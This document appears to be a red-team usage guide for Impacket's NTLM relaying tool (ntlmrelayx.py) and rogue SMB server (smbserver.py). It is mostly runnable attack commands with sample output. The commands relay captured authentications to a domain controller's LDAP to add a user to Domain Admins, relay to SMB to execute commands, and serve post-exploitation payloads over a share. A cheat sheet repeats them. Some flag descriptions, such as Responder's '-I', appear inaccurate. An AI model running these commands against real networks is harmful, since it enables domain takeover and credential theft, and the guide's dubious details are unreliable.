---
title: Impacket: Relaying & servers
package: impacket
summary: NTLM relaying and rogue servers
tags:
  - red-team
---

# Impacket Sub-Documentation: Category 4 - Protocol Relaying & Network Servers

## 1. Overview & Scope

* **Category Focus:** Man-in-the-Middle (MitM) positioning, authentication relaying, protocol downgrade attacks, rogue service hosting, and lightweight file servers for payload delivery.

* **Primary Objective:** Intercept and relay captured NTLM authentications to target services (SMB, LDAP, MSSQL, HTTP) to achieve administrative privilege escalation, or host secure file shares for lateral movement and data exfiltration.

* **Included Scripts:**

  * `ntlmrelayx.py` — Comprehensive NTLM relay attack engine supporting multiple protocols (SMB, LDAP, HTTP, etc.).

  * `smbserver.py` — Lightweight, standalone Python SMB server for sharing files and collecting captured hashes via UNC paths.

## 2. Essential Parameters & Tool Reference Table

| Tool Name | Core Purpose | Key Specific Flags | Recommended Usage / Notes |
| ----- | ----- | ----- | ----- |
| `ntlmrelayx.py` | NTLM authentication relay | `-t [target]`, `-tf [target_file]`, `-smb2support`, `-c [command]` | Relays incoming NTLM challenges to specified targets. Essential when combined with poisoning tools (e.g., Responder). |
| `ntlmrelayx.py` (LDAP) | AD Privilege Escalation | `--escalate-user [user]`, `--no-da`, `--delegate-access` | When relaying to LDAP/LDAPS, automatically adds users to Domain Admins or configures RBCD. |
| `smbserver.py` | Rogue SMB file server | `-smb2support`, `-username [user]`, `-password [pass]` | Hosts local directory over SMB to facilitate file transfer or trigger NTLM credential prompting. |

## 3. Practical Examples

### Example 1: Relaying NTLM Authentication to LDAP for Domain Privilege Escalation via `ntlmrelayx.py`

#### Scenario

Using `ntlmrelayx.py`, listen for incoming NTLM authentications (e.g., triggered by Responder or LLMNR/NBT-NS poisoning) and relay them to a Domain Controller's LDAP service (`ldap://10.10.10.10`) to elevate a specified user account (`attacker`) to Domain Administrator status.

#### Command Input

```bash
python3 ntlmrelayx.py -t ldap://10.10.10.10 --escalate-user attacker -smb2support


```

#### Command Breakdown

* `ntlmrelayx.py`: Invokes the protocol relay engine.

* `-t ldap://10.10.10.10`: Specifies the target Domain Controller LDAP endpoint.

* `--escalate-user attacker`: Automatically adds the user `attacker` to the Domain Admins group upon successful relay.

* `-smb2support`: Enables compatibility with modern SMB2/SMB3 authentication handshakes.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Protocol Client LDAP loaded...
[*] Setting up HTTP server
[*] Setting up SMB server
[*] Servers started, waiting for connections...
[*] SMBD-Thread-1 (port 445): Connection from 10.10.10.50
[*] Auth (SMBv2) client principal WORKSTATION01$ connected!
[*] Relaying credentials: WORKSTATION01$ -> ldap://10.10.10.10
[+] Authenticated against LDAP successfully.
[+] User attacker successfully added to Domain Admins group!

```

#### Output Analysis

* **Relay Success:** Captured authentication from machine account `WORKSTATION01$` was successfully relayed to the DC's LDAP service.

* **Privilege Escalation:** The target user `attacker` was dynamically added to the Domain Admins group without knowing a domain administrator password.

### Example 2: Hosting a Rogue SMB Share via `smbserver.py`

#### Scenario

Host a local directory containing post-exploitation binaries on the attacker machine via an SMB share to allow target machines to fetch tools or trigger credential prompts via UNC paths.

#### Command Input

```bash
python3 smbserver.py mydata /tmp/payloads -smb2support

```

#### Command Breakdown

* `smbserver.py`: Initiates the lightweight SMB server.

* `mydata`: The name of the published SMB share (`\\<attacker_ip>\mydata`).

* `/tmp/payloads`: Local directory path being served.

* `-smb2support`: Adds support for modern Windows SMB2/SMB3 client connections.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Config file parsed
[*] Incoming connection (10.10.10.50, 49211)
[*] User guest authenticated successfully
[*] Connecting share mydata(Path:/tmp/payloads)

```

#### Output Analysis

* **Share Online:** Share `mydata` is active and serving files from `/tmp/payloads`.

* **Client Access:** Target `10.10.10.50` successfully connected and accessed files via SMB.

## 4. Key Considerations & Best Practices

* **SMB Signing Restrictions:** Modern Windows environments enforce SMB Signing by default on Domain Controllers and servers, which prevents direct SMB-to-SMB relaying. However, relaying SMB authentications to **LDAP / LDAPS** remains highly effective because LDAP signing is often disabled by default.

* **Combining with MitM Tools:** `ntlmrelayx.py` is most powerful when run concurrently with LLMNR, NBT-NS, or mDNS poisoning tools (such as Responder) after disabling Responder's built-in SMB and HTTP servers (`-I` / `-H` flags in Responder).

* **Authentication Requirements:** Ensure firewall rules permit inbound traffic on TCP 445 (SMB) and TCP 80/443 (HTTP) if handling HTTP relay scenarios.

## 5. Quick Cheat Sheet

```bash
# 1. NTLM Relay to LDAP for Privilege Escalation (Add Domain Admin)
python3 ntlmrelayx.py -t ldap://10.10.10.10 --escalate-user username -smb2support

# 2. NTLM Relay to Multiple Targets via File List
python3 ntlmrelayx.py -tf targets.txt -smb2support --socks

# 3. NTLM Relay to SMB with Command Execution
python3 ntlmrelayx.py -t 10.10.10.50 -c "whoami > C:\Windows\Temp\output.txt" -smb2support

# 4. Host Lightweight SMB Share with Authentication Required
python3 smbserver.py share_name /path/to/files -smb2support -username test -password pass

# 5. Dump Captured Hashes (if relay is not possible)
python3 ntlmrelayx.py -t 10.10.10.50 --no-relay

```
